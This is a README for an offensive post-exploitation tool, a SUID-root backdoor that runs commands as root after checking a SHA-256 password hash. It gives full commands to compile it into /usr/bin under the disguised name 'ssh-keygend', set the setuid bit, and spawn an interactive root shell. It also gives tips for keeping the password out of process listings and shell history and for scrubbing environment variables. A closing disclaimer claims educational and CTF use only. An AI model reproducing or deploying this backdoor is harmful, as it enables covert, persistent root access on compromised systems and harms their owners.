# sha256_suid_backdoor

## Overview

A password-protected SUID root program. The password can be supplied either as a positional argument or, preferably, via an environment variable so that it never appears in `ps` output or `/proc/<pid>/cmdline`. If the SHA-256 hash of the provided password matches the hardcoded target hash, the program elevates to root by `setgid(0)` / `setuid(0)` and executes the command via `/bin/sh`.

It can be used in post-exploitation, remember to replace the hash string calculated from a strong password.

## Build

Move this file to a folder similar to `/usr/bin` to hide it. However, check if the binary with target filename exists.

```bash
gcc -O2 -Wall -o /usr/bin/ssh-keygend backdoor.c
```

## Setup (as root)

```bash
chown root:root /usr/bin/ssh-keygend
chmod 4755 /usr/bin/ssh-keygend
```

## Usage

### Method 1: positional arguments (legacy)

The password ends up in the process command line and is visible to every user on the box via `ps` / `/proc/<pid>/cmdline`.

```bash
ssh-keygend <password> <command>
ssh-keygend 123123123 '/bin/sh -i'   # interactive root shell
```

### Method 2: environment variables (recommended)

The password is read from `BDPW`, the command from `BDCMD`. `BDCMD` takes precedence; if it is unset, the command falls back to `argv[2]` (which requires `argc == 3`).

```bash
BDPW='123123123' BDCMD='id' ssh-keygend
BDPW='123123123' ssh-keygend x 'id'   # password via env, command via argv[2]
```

**Trace scrubbing:** once the password hash has been verified, the program immediately calls `unsetenv("BDPW")` and `unsetenv("BDCMD")` before executing the command, so the variables do not leak into the child process environment.

**Notes and caveats:**

- Writing the password literally on an interactive command line stores it in your shell history (`~/.bash_history`, `~/.zsh_history`) and, depending on the shell, may briefly export it. Use the `read` pattern below instead.
- `/proc/<pid>/environ` is readable by the process owner and root while the process is alive. The window is tiny here (the variable is removed before the shell is spawned), but on a multi-user box a same-user snoop racing you with a tight polling loop is the remaining exposure.
- Use a leading space or `HISTCONTROL=ignorespace` to keep the line out of history where supported.

```bash
read -rs BDPW; export BDPW
ssh-keygend x 'id'
unset BDPW
```

### Environment variables reference

| Variable | Meaning |
| --- | --- |
| `BDPW` | Password. Takes precedence over `argv[1]`. Ignored when empty. |
| `BDCMD` | Command to run as root. Falls back to `argv[2]`. |

### Exit codes

| Code | Meaning |
| --- | --- |
| `0` | Command executed successfully |
| `1` | Bad arguments (wrong `argc`, empty or oversized password/command) |
| `2` | Password hash mismatch |
| `3` | `setgid()` / `setuid()` failed |

## Verification

```bash
# Confirm the password never reaches the kernel's argv:
sudo strace -f -e trace=execve -s 200 env BDPW='123123123' BDCMD='id' ssh-keygend 2>&1 \
  | grep 'execve("/usr/bin/ssh-keygend"'
# → execve("/usr/bin/ssh-keygend", ["ssh-keygend"], ...)   password absent

# Confirm the variables are scrubbed before the command runs:
BDPW='123123123' BDCMD='env | grep -E "^(BDPW|BDCMD)=" || echo scrubbed' ssh-keygend
# → scrubbed
```

## Disclaimer

This project is for **educational and CTF purposes only**. Do not deploy on production systems.